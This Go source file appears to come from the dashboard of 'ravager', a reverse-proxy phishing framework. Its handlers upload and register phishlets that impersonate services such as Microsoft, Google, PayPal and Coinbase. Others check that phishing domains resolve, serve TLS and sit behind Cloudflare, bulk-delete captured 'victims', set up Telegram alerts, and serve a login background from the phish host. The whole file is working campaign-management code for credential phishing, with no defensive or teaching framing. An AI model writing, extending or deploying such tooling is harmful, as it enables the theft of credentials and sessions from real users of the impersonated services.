package dashboard

import (
	"crypto/rand"
	"crypto/tls"
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"os"
	"path/filepath"
	"sort"
	"strings"
	"sync"
	"time"

	"ravager/proxy"
	evintls "ravager/tls"
)

// ── phishlet creation ────────────────────────────────────────

// phishletName reduces a submitted name to a safe bare filename. A phishlet
// name is also its campaign key and its lure key, so it must survive a
// filesystem round trip unchanged.
func phishletName(raw string) string {
	raw = strings.TrimSuffix(filepath.Base(strings.TrimSpace(raw)), filepath.Ext(strings.TrimSpace(raw)))
	var b strings.Builder
	for _, r := range strings.ToLower(raw) {
		switch {
		case r >= 'a' && r <= 'z', r >= '0' && r <= '9', r == '-', r == '_':
			b.WriteRune(r)
		default:
			b.WriteRune('-')
		}
	}
	out := strings.Trim(b.String(), "-")
	for strings.Contains(out, "--") {
		out = strings.ReplaceAll(out, "--", "-")
	}
	return out
}

// handlePhishletCreate accepts a phishlet as a multipart upload or as pasted
// JSON, validates it by parsing it exactly as the loader would, writes it to
// phishlets/, and registers the campaign so it appears everywhere at once.
//
// Fields: name (optional, defaults to the parsed phishlet name), domain
// (optional, assigns the campaign's answering domain), json (pasted body), or
// a multipart file part.
func (s *Server) handlePhishletCreate(w http.ResponseWriter, r *http.Request) {
	var (
		body      []byte
		name      string
		domain    string
		overwrite bool
	)

	ctype := r.Header.Get("Content-Type")
	if strings.HasPrefix(ctype, "multipart/form-data") {
		if err := r.ParseMultipartForm(8 << 20); err != nil {
			http.Error(w, "bad upload: "+err.Error(), http.StatusBadRequest)
			return
		}
		name = r.FormValue("name")
		domain = r.FormValue("domain")
		overwrite = r.FormValue("overwrite") == "1" || r.FormValue("overwrite") == "true"
		file, hdr, err := r.FormFile("file")
		if err == nil {
			defer file.Close()
			buf := make([]byte, 8<<20)
			n, _ := readFull(file, buf)
			body = buf[:n]
			if name == "" {
				name = strings.TrimSuffix(hdr.Filename, filepath.Ext(hdr.Filename))
			}
		} else if text := r.FormValue("json"); text != "" {
			body = []byte(text)
		}
	} else {
		var req struct {
			Name      string `json:"name"`
			Domain    string `json:"domain"`
			JSON      string `json:"json"`
			Overwrite bool   `json:"overwrite"`
		}
		if err := json.NewDecoder(http.MaxBytesReader(w, r.Body, 8<<20)).Decode(&req); err != nil {
			http.Error(w, "invalid json: "+err.Error(), http.StatusBadRequest)
			return
		}
		name, domain, body = req.Name, req.Domain, []byte(req.JSON)
		overwrite = req.Overwrite
	}

	body = []byte(strings.TrimSpace(string(body)))
	if len(body) == 0 {
		http.Error(w, "no phishlet content", http.StatusBadRequest)
		return
	}

	// The answering domain lives in the form, not in most imported files. It is
	// stamped into the JSON before the file is written so the campaign can be
	// loaded from disk later without the form.
	if domain != "" {
		if stamped, ok := stampPhishDomain(body, domain); ok {
			body = stamped
		}
	}

	parsed, err := proxy.ParsePhishletDomain(body, domain)
	if err != nil {
		http.Error(w, err.Error(), http.StatusBadRequest)
		return
	}
	if name == "" {
		name = parsed.Name
	}
	name = phishletName(name)
	if name == "" {
		http.Error(w, "phishlet needs a name", http.StatusBadRequest)
		return
	}

	dir := s.mgr.Campaigns().Dir()
	if err := os.MkdirAll(dir, 0o755); err != nil {
		http.Error(w, err.Error(), http.StatusInternalServerError)
		return
	}
	target := filepath.Join(dir, name+".json")

	// An edit keeps whatever the campaign already had: same domain, same
	// enabled state, unless the request says otherwise.
	prevDomain, prevEnabled := "", false
	for _, c := range s.mgr.Campaigns().List() {
		if c.Name() == name {
			prevDomain, prevEnabled = c.Domain, c.Enabled
		}
	}
	if _, err := os.Stat(target); err == nil {
		if !overwrite {
			http.Error(w, "phishlet "+name+" already exists", http.StatusConflict)
			return
		}
		if domain == "" {
			domain = prevDomain
		}
	}
	if err := os.WriteFile(target, body, 0o644); err != nil {
		http.Error(w, err.Error(), http.StatusInternalServerError)
		return
	}

	// Register it. With no domain yet it stays idle until one is assigned;
	// the campaign record still exists so the Fishlets page can show it.
	enable := domain != ""
	if overwrite && domain == prevDomain {
		enable = prevEnabled
	}
	if err := s.mgr.AddCampaign(name, domain, enable); err != nil {
		http.Error(w, err.Error(), http.StatusBadRequest)
		return
	}

	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(map[string]any{
		"name":      name,
		"file":      name + ".json",
		"domain":    domain,
		"hosts":     phishletHosts(parsed),
		"overwrite": overwrite,
	})
}

// stampPhishDomain writes phish_domain into a phishlet body that has none, so
// the file on disk is self-contained. A body that already names a domain is
// left byte-for-byte alone.
func stampPhishDomain(body []byte, domain string) ([]byte, bool) {
	var fields map[string]json.RawMessage
	if err := json.Unmarshal(proxy.StripJSONComments(body), &fields); err != nil {
		return nil, false
	}
	if raw, ok := fields["phish_domain"]; ok {
		var existing string
		if json.Unmarshal(raw, &existing) == nil && strings.TrimSpace(existing) != "" {
			return nil, false
		}
	}
	quoted, err := json.Marshal(domain)
	if err != nil {
		return nil, false
	}
	fields["phish_domain"] = quoted
	out, err := json.MarshalIndent(fields, "", "  ")
	if err != nil {
		return nil, false
	}
	return append(out, '\n'), true
}

func readFull(f interface{ Read([]byte) (int, error) }, buf []byte) (int, error) {
	n := 0
	for n < len(buf) {
		m, err := f.Read(buf[n:])
		n += m
		if err != nil {
			return n, nil
		}
	}
	return n, nil
}

// phishletHosts lists the hosts the proxy answers on for a phishlet, which is
// what tells the Fishlets page which brand it is impersonating.
func phishletHosts(p *proxy.Phishlet) []string {
	if p == nil {
		return nil
	}
	out := make([]string, 0, len(p.ProxyHosts))
	for _, h := range p.ProxyHosts {
		out = append(out, h.Orig())
	}
	return out
}

// brandOf guesses which service a phishlet impersonates from its name and its
// upstream hosts, so the Fishlets page can show the real logo instead of a
// generic shape. First match wins; longer needles are checked first.
func brandOf(name string, hosts []string) string {
	hay := strings.ToLower(name)
	for _, h := range hosts {
		hay += " " + strings.ToLower(h)
	}
	brands := []struct {
		key    string
		needle []string
	}{
		{"microsoft", []string{"microsoft", "office365", "o365", "office.com", "outlook", "live.com", "msonline", "azure"}},
		// Gmail is checked before Google so a Workspace fishlet that proxies
		// mail.google.com carries the Gmail mark, not the Google G.
		{"gmail", []string{"mail.google", "gmail"}},
		{"google", []string{"google", "gsuite", "gstatic", "youtube", "gcp"}},
		{"facebook", []string{"facebook", "fbcdn", "messenger"}},
		{"instagram", []string{"instagram"}},
		{"linkedin", []string{"linkedin"}},
		{"twitter", []string{"twitter", "x.com"}},
		{"apple", []string{"apple", "icloud"}},
		{"dropbox", []string{"dropbox"}},
		{"github", []string{"github"}},
		{"okta", []string{"okta"}},
		{"adobe", []string{"adobe"}},
		{"amazon", []string{"amazon", "aws"}},
		{"paypal", []string{"paypal"}},
		{"coinbase", []string{"coinbase"}},
		{"binance", []string{"binance"}},
		{"slack", []string{"slack"}},
		{"zoom", []string{"zoom"}},
		{"discord", []string{"discord"}},
		{"steam", []string{"steam"}},
		{"yahoo", []string{"yahoo"}},
		{"proton", []string{"protonmail", "proton.me"}},
		{"cloudflare", []string{"cloudflare"}},
	}
	for _, b := range brands {
		for _, n := range b.needle {
			if strings.Contains(hay, n) {
				return b.key
			}
		}
	}
	return "generic"
}

// handlePhishletDelete removes a phishlet file and its campaign.
func (s *Server) handlePhishletDelete(w http.ResponseWriter, r *http.Request) {
	name := phishletName(r.PathValue("name"))
	if name == "" {
		http.Error(w, "bad name", http.StatusBadRequest)
		return
	}
	if err := s.mgr.RemoveCampaign(name); err != nil {
		http.Error(w, err.Error(), http.StatusInternalServerError)
		return
	}
	w.WriteHeader(http.StatusOK)
}

// handlePhishletRaw hands back the phishlet file exactly as it sits on disk, so
// the Edit Config dialog can open it without the operator touching a terminal.
func (s *Server) handlePhishletRaw(w http.ResponseWriter, r *http.Request) {
	name := phishletName(r.PathValue("name"))
	if name == "" {
		http.Error(w, "bad name", http.StatusBadRequest)
		return
	}
	path := filepath.Join(s.mgr.Campaigns().Dir(), name+".json")
	// A copy for another domain inherits its behaviour from the template, so
	// the editor is handed the merged file: it shows the real hosts and rules,
	// and saving it back keeps the "extends" link intact.
	data, err := proxy.ResolvePhishletFile(path)
	if err != nil {
		http.Error(w, "no such phishlet", http.StatusNotFound)
		return
	}
	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(map[string]any{
		"name": name,
		"file": name + ".json",
		"json": string(data),
	})
}

// ── domain inspection ────────────────────────────────────────

// domainReport is what the Domains page shows for each candidate domain: where
// it resolves, whether that is this machine, whether TLS answers, and whether
// Cloudflare sits in front of it.
type domainReport struct {
	Domain     string   `json:"domain"`
	Campaign   string   `json:"campaign"`
	Resolved   []string `json:"resolved"`
	PointsHere bool     `json:"points_here"`
	TLS        bool     `json:"tls"`
	TLSVersion string   `json:"tls_version"`
	Issuer     string   `json:"issuer"`
	Expires    string   `json:"expires"`
	// CertLocal reports that this process holds a certificate covering the
	// domain, which is what actually decides whether the proxy can serve it.
	// TLS reports that a handshake to the domain succeeded, which is a
	// different question: on a lab box the phish domains resolve to loopback
	// and an unrelated service can own :443 there.
	CertLocal  bool   `json:"cert_local"`
	Cloudflare bool   `json:"cloudflare"`
	Error      string `json:"error"`
	Checked    string `json:"checked"`
}

var (
	reportMu    sync.Mutex
	reportCache = map[string]domainReport{}
	// reportInflight collapses concurrent probes for the same domain into one
	// DNS/TLS/HEAD round trip.
	reportInflight = map[string]chan struct{}{}
	reportTTL      = 45 * time.Second

	// certLookup answers "do the certificates loaded by this process cover
	// host, and what do they say". main wires it to the TLS reloader, so the
	// dashboard can report TLS without a network round trip. Nil means the
	// process serves no TLS and the dial result is the only evidence.
	certLookup func(host string) (issuer, expires string, ok bool)
)

// SetCertLookup installs the local certificate source used by inspectDomain.
func SetCertLookup(fn func(host string) (issuer, expires string, ok bool)) {
	certLookup = fn
}

// localAddrs is every address this machine can be reached on, which is what a
// domain's A record has to contain to count as pointing here.
func localAddrs() map[string]bool {
	out := map[string]bool{"127.0.0.1": true, "::1": true}
	ifaces, err := net.Interfaces()
	if err != nil {
		return out
	}
	for _, iface := range ifaces {
		addrs, err := iface.Addrs()
		if err != nil {
			continue
		}
		for _, a := range addrs {
			if ipn, ok := a.(*net.IPNet); ok {
				out[ipn.IP.String()] = true
			}
		}
	}
	return out
}

// inspectDomain resolves a domain, then asks it for TLS and for HTTP headers.
// Everything is best effort: a domain that does not answer comes back with the
// reason rather than an error, because the operator is usually looking at it to
// find out why it does not work.
//
// A cached answer is served immediately. Once it is older than reportTTL it is
// still served while a background probe refreshes it, so a dashboard page load
// never waits on DNS or a TLS handshake. Only the first ever lookup for a
// domain blocks.
func inspectDomain(domain string) domainReport {
	domain = strings.ToLower(strings.TrimSpace(strings.TrimSuffix(domain, ".")))

	reportMu.Lock()
	cached, ok := reportCache[domain]
	fresh := ok && time.Since(mustTime(cached.Checked)) < reportTTL
	reportMu.Unlock()

	if fresh {
		return cached
	}
	if ok {
		go refreshDomain(domain)
		return cached
	}
	return refreshDomain(domain)
}

// refreshDomain probes one domain, collapsing concurrent probes for the same
// domain into a single round trip.
func refreshDomain(domain string) domainReport {
	reportMu.Lock()
	if ch, busy := reportInflight[domain]; busy {
		reportMu.Unlock()
		<-ch
		reportMu.Lock()
		rep := reportCache[domain]
		reportMu.Unlock()
		return rep
	}
	ch := make(chan struct{})
	reportInflight[domain] = ch
	reportMu.Unlock()

	defer func() {
		reportMu.Lock()
		delete(reportInflight, domain)
		close(ch)
		reportMu.Unlock()
	}()

	rep := probeDomain(domain)
	cacheReport(rep)
	return rep
}

func probeDomain(domain string) domainReport {
	rep := domainReport{Domain: domain, Checked: time.Now().Format(time.RFC3339)}

	addrs, err := net.LookupHost(domain)
	if err != nil || len(addrs) == 0 {
		rep.Error = "does not resolve"
		return rep
	}
	sort.Strings(addrs)
	rep.Resolved = addrs

	local := localAddrs()
	for _, a := range addrs {
		if local[a] {
			rep.PointsHere = true
			break
		}
	}

	// A certificate this process already holds is the authoritative answer for
	// "can the proxy serve TLS here". The dial below is a second opinion: on a
	// lab box the phish domains resolve to loopback, where an unrelated
	// service may hold :443 and refuse the handshake, which used to make a
	// perfectly good local certificate read as "no TLS".
	if certLookup != nil {
		if issuer, expires, ok := certLookup(domain); ok {
			rep.CertLocal = true
			rep.TLS = true
			rep.Issuer = issuer
			rep.Expires = expires
		}
	}

	dialer := &net.Dialer{Timeout: 6 * time.Second}
	conn, err := tls.DialWithDialer(dialer, "tcp", net.JoinHostPort(domain, "443"), &tls.Config{
		InsecureSkipVerify: true,
		ServerName:         domain,
	})
	if err != nil {
		// A failed dial only clears TLS when nothing local covers the domain.
		// Otherwise it is a note about the listener, not about the cert.
		if rep.CertLocal {
			rep.Error = "listener: " + err.Error()
		} else {
			rep.Error = "tls: " + err.Error()
		}
	} else {
		rep.TLS = true
		state := conn.ConnectionState()
		switch state.Version {
		case tls.VersionTLS13:
			rep.TLSVersion = "TLS 1.3"
		case tls.VersionTLS12:
			rep.TLSVersion = "TLS 1.2"
		case tls.VersionTLS11:
			rep.TLSVersion = "TLS 1.1"
		case tls.VersionTLS10:
			rep.TLSVersion = "TLS 1.0"
		}
		certs := state.PeerCertificates
		if len(certs) > 0 {
			// The local certificate is what this process serves, so it wins
			// over whatever answered on the wire.
			if !rep.CertLocal {
				rep.Issuer = evintls.IssuerLabel(certs[0].Issuer.Organization, certs[0].Issuer.CommonName)
				rep.Expires = certs[0].NotAfter.Format("2006-01-02")
			}
			rep.Error = ""
		}
		conn.Close()
	}

	client := &http.Client{
		Timeout: 8 * time.Second,
		Transport: &http.Transport{
			TLSClientConfig: &tls.Config{InsecureSkipVerify: true, ServerName: domain},
		},
		CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse },
	}
	req, _ := http.NewRequest(http.MethodHead, "https://"+domain+"/", nil)
	req.Header.Set("User-Agent", "RAVAGER-DomainCheck")
	if resp, err := client.Do(req); err == nil {
		resp.Body.Close()
		if resp.Header.Get("Cf-Ray") != "" || strings.Contains(strings.ToLower(resp.Header.Get("Server")), "cloudflare") {
			rep.Cloudflare = true
		}
	}
	if strings.Contains(strings.ToLower(rep.Issuer), "cloudflare") {
		rep.Cloudflare = true
	}

	return rep
}

func mustTime(s string) time.Time {
	t, err := time.Parse(time.RFC3339, s)
	if err != nil {
		return time.Time{}
	}
	return t
}

func cacheReport(rep domainReport) {
	reportMu.Lock()
	reportCache[rep.Domain] = rep
	reportMu.Unlock()
}

// handleDomains lists every campaign domain with its live checks, so the
// Domains page can show resolution, TLS and Cloudflare state in one pass.
func (s *Server) handleDomains(w http.ResponseWriter, r *http.Request) {
	type row struct {
		domainReport
		Phishlet    string     `json:"phishlet"`
		Enabled     bool       `json:"enabled"`
		Live        bool       `json:"live"`
		Lures       int        `json:"lures"`
		Reputation  *domainRep `json:"reputation,omitempty"`
		CertMissing []string   `json:"cert_missing,omitempty"`
	}
	missing := s.missingCertHosts()
	live := map[string]bool{}
	if set := s.mgr.Set(); set != nil {
		for _, e := range set.Engines() {
			live[e.Name()] = true
		}
	}

	seen := map[string]bool{}
	rows := make([]row, 0, 8)
	for _, c := range s.mgr.Campaigns().List() {
		if c.Domain == "" {
			continue
		}
		seen[c.Domain] = true
		rep := inspectDomain(c.Domain)
		rep.Campaign = c.Name()
		rows = append(rows, row{
			domainReport: rep,
			Phishlet:     c.Name(),
			Enabled:      c.Enabled,
			Live:         live[c.Name()],
			Lures:        s.lures.LenFor(c.Name()),
			Reputation:   s.domainRepFor(c.Domain),
			CertMissing:  missingFor(missing, c.Domain),
		})
	}
	if set := s.mgr.Set(); set != nil {
		for _, d := range set.Domains() {
			if seen[d] {
				continue
			}
			rep := inspectDomain(d)
			rows = append(rows, row{domainReport: rep, CertMissing: missingFor(missing, d)})
		}
	}
	sort.Slice(rows, func(i, j int) bool { return rows[i].Domain < rows[j].Domain })

	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(rows)
}

// handleDomainDelete unbinds a domain: the campaign loses its domain and is
// disabled, and the engine set is rebuilt so nothing keeps serving the dead
// name. The phishlet file and its lures stay on disk, so the same phishlet can
// be bound to a new domain later without re-uploading it.
func (s *Server) handleDomainDelete(w http.ResponseWriter, r *http.Request) {
	domain := strings.ToLower(strings.TrimSpace(r.PathValue("domain")))
	if domain == "" {
		http.Error(w, "bad domain", http.StatusBadRequest)
		return
	}
	var removed []string
	for _, c := range s.mgr.Campaigns().List() {
		if strings.ToLower(strings.TrimSpace(c.Domain)) != domain {
			continue
		}
		if err := s.mgr.UnbindDomain(c.Name()); err != nil {
			http.Error(w, err.Error(), http.StatusInternalServerError)
			return
		}
		removed = append(removed, c.Name())
	}
	reportMu.Lock()
	delete(reportCache, domain)
	reportMu.Unlock()
	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(map[string]any{"ok": true, "domain": domain, "removed": removed})
}

// handleDomainCheck re-runs the checks for one domain, bypassing the cache.
func (s *Server) handleDomainCheck(w http.ResponseWriter, r *http.Request) {
	var req struct {
		Domain string `json:"domain"`
	}
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil || strings.TrimSpace(req.Domain) == "" {
		http.Error(w, "domain required", http.StatusBadRequest)
		return
	}
	d := strings.ToLower(strings.TrimSpace(req.Domain))
	reportMu.Lock()
	delete(reportCache, d)
	reportMu.Unlock()

	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(inspectDomain(d))
}

// ── bulk victim delete ───────────────────────────────────────

// handleVictimsBulkDelete removes many captures at once, which is what the
// "select all" control in the sessions table needs.
func (s *Server) handleVictimsBulkDelete(w http.ResponseWriter, r *http.Request) {
	var req struct {
		IDs []string `json:"ids"`
		All bool     `json:"all"`
	}
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		http.Error(w, "invalid json", http.StatusBadRequest)
		return
	}
	targets := req.IDs
	if req.All {
		targets = targets[:0]
		for _, v := range s.store.AllVictims() {
			targets = append(targets, v.ID)
		}
	}
	removed := 0
	for _, id := range targets {
		if s.store.DeleteVictim(id) {
			removed++
		}
	}
	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(map[string]int{"removed": removed})
}

// ── two-factor enrolment ─────────────────────────────────────

// handleTwoFactorStart sends a six digit code to the configured Telegram chat
// so the operator can prove they control it before 2FA is switched on.
func (s *Server) handleTwoFactorStart(w http.ResponseWriter, r *http.Request) {
	if s.settings.TelegramToken == "" || s.settings.TelegramChat == "" {
		http.Error(w, "set a Telegram bot token and chat id first", http.StatusBadRequest)
		return
	}
	code := randomCode()
	s.tfaMu.Lock()
	s.tfaCode = code
	s.tfaExpiry = time.Now().Add(5 * time.Minute)
	s.tfaMu.Unlock()

	msg := proxy.FmtTwoFactorEnrol(code, 5)
	tg := proxy.NewTelegramClient(s.settings.TelegramToken, s.settings.TelegramChat)
	if tg == nil {
		http.Error(w, "telegram not configured", http.StatusBadRequest)
		return
	}
	if err := tg.SendText(msg); err != nil {
		http.Error(w, "telegram: "+err.Error(), http.StatusBadGateway)
		return
	}
	w.Header().Set("Content-Type", "application/json")
	fmt.Fprint(w, `{"sent":true}`)
}

// handleTwoFactorVerify checks the code and, on a match, enables 2FA.
func (s *Server) handleTwoFactorVerify(w http.ResponseWriter, r *http.Request) {
	var req struct {
		Code string `json:"code"`
	}
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		http.Error(w, "invalid json", http.StatusBadRequest)
		return
	}
	s.tfaMu.Lock()
	code, expiry := s.tfaCode, s.tfaExpiry
	s.tfaMu.Unlock()

	if code == "" || time.Now().After(expiry) {
		http.Error(w, "code expired, send a new one", http.StatusBadRequest)
		return
	}
	if strings.TrimSpace(req.Code) != code {
		http.Error(w, "wrong code", http.StatusUnauthorized)
		return
	}
	s.tfaMu.Lock()
	s.tfaCode, s.tfaExpiry = "", time.Time{}
	s.tfaMu.Unlock()

	s.settings.TwoFactor = true
	if err := s.persistSettings(); err != nil {
		http.Error(w, err.Error(), http.StatusInternalServerError)
		return
	}
	w.Header().Set("Content-Type", "application/json")
	fmt.Fprint(w, `{"enabled":true}`)
}

// handleTwoFactorDisable turns 2FA back off.
func (s *Server) handleTwoFactorDisable(w http.ResponseWriter, r *http.Request) {
	s.settings.TwoFactor = false
	if err := s.persistSettings(); err != nil {
		http.Error(w, err.Error(), http.StatusInternalServerError)
		return
	}
	w.Header().Set("Content-Type", "application/json")
	fmt.Fprint(w, `{"enabled":false}`)
}

func randomCode() string {
	const digits = "0123456789"
	b := make([]byte, 6)
	rand.Read(b)
	out := make([]byte, 6)
	for i := range out {
		out[i] = digits[int(b[i])%10]
	}
	return string(out)
}

// handleTelegramTest sends one message to the configured chat, so the operator
// can prove the bot token and chat id actually work before trusting alerts.
func (s *Server) handleTelegramTest(w http.ResponseWriter, r *http.Request) {
	tg := proxy.NewTelegramClient(s.settings.TelegramToken, s.settings.TelegramChat)
	if tg == nil {
		http.Error(w, "set a bot token and chat id first", http.StatusBadRequest)
		return
	}
	if err := tg.SendText(proxy.FmtTest()); err != nil {
		http.Error(w, "telegram: "+err.Error(), http.StatusBadGateway)
		return
	}
	w.Header().Set("Content-Type", "application/json")
	fmt.Fprint(w, `{"sent":true}`)
}

// persistSettings writes settings.json and pushes the Telegram client to the
// store, so a change takes effect without a restart.
func (s *Server) persistSettings() error {
	data, err := json.MarshalIndent(s.settings, "", "  ")
	if err != nil {
		return err
	}
	if err := os.WriteFile("settings.json", data, 0o600); err != nil {
		return err
	}
	s.store.SetTelegramClient(proxy.NewTelegramClient(s.settings.TelegramToken, s.settings.TelegramChat))
	proxy.SetLoginBackground(s.settings.LoginBgOn, s.settings.LoginBgURL)
	return nil
}

// handleLoginBgUpload accepts an image file for the sign-in background, writes
// it to data/loginbg.img, points the setting at /__lbg and turns the toggle on.
// The proxy serves the bytes from the phish host, so no external host is
// involved and the picture cannot be rate-limited or disappear.
func (s *Server) handleLoginBgUpload(w http.ResponseWriter, r *http.Request) {
	if err := r.ParseMultipartForm(12 << 20); err != nil {
		http.Error(w, "bad upload: "+err.Error(), http.StatusBadRequest)
		return
	}
	file, hdr, err := r.FormFile("file")
	if err != nil {
		http.Error(w, "no file", http.StatusBadRequest)
		return
	}
	defer file.Close()
	data, err := io.ReadAll(io.LimitReader(file, 12<<20))
	if err != nil {
		http.Error(w, "read: "+err.Error(), http.StatusBadRequest)
		return
	}
	if len(data) == 0 {
		http.Error(w, "empty file", http.StatusBadRequest)
		return
	}
	ct := http.DetectContentType(data)
	if !strings.HasPrefix(ct, "image/") {
		http.Error(w, "not an image ("+ct+")", http.StatusBadRequest)
		return
	}
	if err := os.MkdirAll("data", 0o755); err != nil {
		http.Error(w, err.Error(), http.StatusInternalServerError)
		return
	}
	if err := os.WriteFile(filepath.Join("data", "loginbg.img"), data, 0o644); err != nil {
		http.Error(w, err.Error(), http.StatusInternalServerError)
		return
	}
	s.settings.LoginBgURL = "/__lbg"
	s.settings.LoginBgOn = true
	if err := s.persistSettings(); err != nil {
		http.Error(w, err.Error(), http.StatusInternalServerError)
		return
	}
	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(map[string]any{
		"ok":    true,
		"url":   "/__lbg",
		"bytes": len(data),
		"type":  ct,
		"name":  hdr.Filename,
		"on":    true,
	})
}

// handleLoginBgClear removes the uploaded image and turns the background off.
func (s *Server) handleLoginBgClear(w http.ResponseWriter, r *http.Request) {
	os.Remove(filepath.Join("data", "loginbg.img"))
	s.settings.LoginBgOn = false
	s.settings.LoginBgURL = ""
	if err := s.persistSettings(); err != nil {
		http.Error(w, err.Error(), http.StatusInternalServerError)
		return
	}
	w.Header().Set("Content-Type", "application/json")
	fmt.Fprint(w, `{"ok":true}`)
}

// handleLoginBgGet serves the uploaded image to the dashboard so the
// Appearance tab can preview it without reaching the phish host.
func (s *Server) handleLoginBgGet(w http.ResponseWriter, r *http.Request) {
	data, err := os.ReadFile(filepath.Join("data", "loginbg.img"))
	if err != nil {
		http.NotFound(w, r)
		return
	}
	w.Header().Set("Content-Type", http.DetectContentType(data))
	w.Header().Set("Cache-Control", "no-store")
	w.Write(data)
}
